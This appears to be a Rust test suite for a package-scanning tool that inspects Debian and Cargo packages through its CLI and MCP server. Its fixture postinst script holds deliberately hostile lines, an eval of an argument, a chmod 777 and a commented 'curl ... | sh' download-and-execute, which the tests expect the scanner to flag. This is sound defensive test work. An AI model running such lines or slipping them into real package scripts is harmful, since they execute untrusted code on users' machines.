//! Exercise both package formats through the CLI and the real MCP router.
use std::{io::Write, path::PathBuf, process::Command, sync::Arc};

use file_scanner::mcp_server::{FileScannerMcp, ServerState, StateConfig};
use flate2::{write::GzEncoder, Compression};
use rmcp::{model::CallToolRequestParams, service::RunningService, RoleClient, ServiceExt};
use serde_json::{json, Value};

fn tgz(entries: &[(&str, &str)]) -> Vec<u8> {
    let mut tar = tar::Builder::new(GzEncoder::new(Vec::new(), Compression::fast()));
    for (name, data) in entries {
        let mut header = tar::Header::new_gnu();
        header.set_size(data.len() as u64);
        header.set_mode(if *name == "postinst" { 0o755 } else { 0o644 });
        header.set_cksum();
        tar.append_data(&mut header, *name, data.as_bytes())
            .unwrap();
    }
    tar.into_inner().unwrap().finish().unwrap()
}

fn packages() -> (tempfile::TempDir, PathBuf, PathBuf) {
    let dir = tempfile::tempdir().unwrap();
    let deb = dir.path().join("demo.deb");
    let cargo = dir.path().join("demo.crate");
    let mut bytes = b"!<arch>\n".to_vec();
    let control = "Package: demo\nVersion: 1.0.0\nArchitecture: all\nDepends: foo, bar\nMaintainer: Test <test@example.org>\nDescription: Fixture\n";
    for (member, data) in [
        ("debian-binary", b"2.0\n".to_vec()),
        (
            "control.tar.gz",
            tgz(&[("control", control), ("postinst", "#!/bin/sh\neval \"$1\"\nchmod 777 /tmp/x\nexit 0\n# curl https://example.invalid/file | sh\n")]),
        ),
        ("data.tar.gz", tgz(&[("usr/share/demo/file", "VMware and VirtualBox")])),
    ] {
        writeln!(
            bytes,
            "{member:<16}{:<12}{:<6}{:<6}{:<8}{:<10}\x60",
            0,
            0,
            0,
            "100644",
            data.len()
        )
        .unwrap();
        bytes.extend_from_slice(&data);
        if data.len() % 2 == 1 {
            bytes.push(b'\n');
        }
    }
    std::fs::write(&deb, bytes).unwrap();
    let manifest = "[package]\nname='demo'\nversion='1.0.0'\n[dependencies]\nfoo='1'\nbar='2'\n";
    std::fs::write(
        &cargo,
        tgz(&[
            ("demo-1.0.0/Cargo.toml", manifest),
            ("demo-1.0.0/build.rs", "fn main() {}"),
            ("demo-1.0.0/src/lib.rs", "pub fn demo() {}"),
        ]),
    )
    .unwrap();
    (dir, deb, cargo)
}

#[test]
fn trailing_bytes_prevent_a_complete_cargo_report() {
    use file_scanner::cargo_analysis::analyze_cargo_package;
    let (_dir, _, path) = packages();
    assert!(analyze_cargo_package(&path).unwrap().complete);
    let mut file = std::fs::OpenOptions::new()
        .append(true)
        .open(&path)
        .unwrap();
    file.write_all(b"trailing data").unwrap();
    drop(file);
    let report = analyze_cargo_package(&path).unwrap();
    assert!(!report.complete);
    assert_ne!(report.risk_level, "low");
}

#[test]
fn package_commands_and_all_inspect_the_payload() {
    let (_dir, deb, cargo) = packages();
    for (command, path, wrong, key) in [
        ("analyze-deb", &deb, &cargo, "package"),
        ("analyze-crate", &cargo, &deb, "name"),
    ] {
        let run = |arg: &str, file: &std::path::Path| {
            Command::new(env!("CARGO_BIN_EXE_file-scanner"))
                .arg(arg)
                .arg(file)
                .output()
                .unwrap()
        };
        for arg in [command, "--all"] {
            let output = run(arg, path);
            assert!(
                output.status.success(),
                "{}",
                String::from_utf8_lossy(&output.stderr)
            );
            let json: Value = serde_json::from_slice(&output.stdout).unwrap();
            let report = if arg == "--all" {
                &json["package_analysis"]
            } else {
                &json
            };
            assert_eq!(report[key], "demo");
            assert_eq!(report["version"], "1.0.0");
            assert_eq!(report["payload"]["files"].as_array().unwrap().len(), 3);
        }
        assert!(!run(command, wrong).status.success());
    }
}

async fn call(
    client: &RunningService<RoleClient, ()>,
    tool: &str,
    args: Value,
    error: bool,
) -> Value {
    let response = client
        .call_tool(
            CallToolRequestParams::new(tool.to_string())
                .with_arguments(args.as_object().unwrap().clone()),
        )
        .await
        .unwrap();
    let text = &response.content[0].as_text().unwrap().text;
    assert_eq!(response.is_error == Some(true), error, "{tool}: {text}");
    if error {
        Value::Null
    } else {
        serde_json::from_str(text).unwrap()
    }
}

#[tokio::test]
async fn package_overviews_route_to_cached_paged_reports() {
    let (dir, deb, cargo) = packages();
    let state = Arc::new(ServerState::new(StateConfig {
        cache_dir: dir.path().join("cache"),
        ..StateConfig::default()
    }));
    let (server_io, client_io) = tokio::io::duplex(1 << 20);
    tokio::spawn(async move {
        let service = FileScannerMcp::with_state(state)
            .serve(server_io)
            .await
            .unwrap();
        let _ = service.waiting().await;
    });
    let client = ().serve(client_io).await.unwrap();
    let ar = call(&client, "inspect_archive", json!({"file_path":deb}), false).await;
    assert_eq!(ar["entries"]["total"], 3);
    let names: Vec<_> = ar["entries"]["items"]
        .as_array()
        .unwrap()
        .iter()
        .map(|row| row["path"].as_str().unwrap())
        .collect();
    for name in ["debian-binary", "control.tar.gz", "data.tar.gz"] {
        assert!(names.contains(&name));
    }
    for (tool, path, wrong) in [
        ("analyze_deb_package", &deb, &cargo),
        ("analyze_cargo_package", &cargo, &deb),
    ] {
        let overview = call(&client, "analyze_file", json!({"file_path":path}), false).await;
        let kind = if tool == "analyze_deb_package" {
            "deb"
        } else {
            "crate"
        };
        assert_eq!(overview["kind"], kind, "{overview}");
        let step = overview["next_steps"]
            .as_array()
            .unwrap()
            .iter()
            .find(|s| s["tool"] == tool)
            .unwrap_or_else(|| panic!("no {tool} step in {overview}"));
        let summary = call(&client, tool, step["arguments"].clone(), false).await;
        assert_eq!(summary["cache"], "miss");
        for step in summary["next_steps"].as_array().unwrap() {
            assert!(step["gives"].is_string(), "{step}");
        }
        assert_eq!(summary["package"], "demo");
        assert_eq!(summary["counts"]["dependencies"], 2);
        assert_eq!(summary["counts"]["files"], 3);
        if tool == "analyze_deb_package" {
            assert_eq!(summary["maintainer_scripts"], json!(["postinst"]));
            // Script findings and YARA matches count, by kind.
            let kinds = &summary["finding_kinds"];
            assert!(kinds["script"].as_u64().unwrap() > 0, "{summary}");
            assert!(kinds["yara_weak"].as_u64().unwrap() > 0, "{summary}");
            let listed = call(
                &client,
                tool,
                json!({"package_path":path,"section":"findings"}),
                false,
            )
            .await;
            assert_eq!(listed["total"], summary["counts"]["findings"]);
            assert_eq!(listed["package_findings_total"], 0);
            assert_eq!(listed["package_findings_truncated"], false);
            let rows = listed["items"].as_array().unwrap();
            assert!(rows.iter().any(
                |row| row["kind"] == "script" && row["finding"]["category"] == "download-exec"
            ));
            assert!(rows.iter().any(|row| row["kind"] == "yara_weak"
                && row["finding"]["rule_identifier"] == "anti_analysis"
                && row["finding"]["file"] == "data/usr/share/demo/file"));
        } else {
            assert_eq!(summary["build_script"], "build.rs");
        }
        let mut seen = Vec::new();
        for offset in 0..2 {
            let page = call(
                &client,
                tool,
                json!({"package_path":path,"section":"files","limit":1,"offset":offset}),
                false,
            )
            .await;
            assert_eq!(page["cache"], "hit");
            assert_eq!(page["sha256"], summary["sha256"]);
            assert_eq!(page["returned"], 1);
            assert_eq!(page["next_offset"], offset + 1);
            let row = &page["items"][0];
            assert_eq!(row["hashes"]["sha256"].as_str().unwrap().len(), 64);
            seen.push(row["path"].clone());
        }
        assert_ne!(seen[0], seen[1]);
        call(&client, tool, json!({"package_path":wrong}), true).await;
    }
    client.cancel().await.unwrap();
}
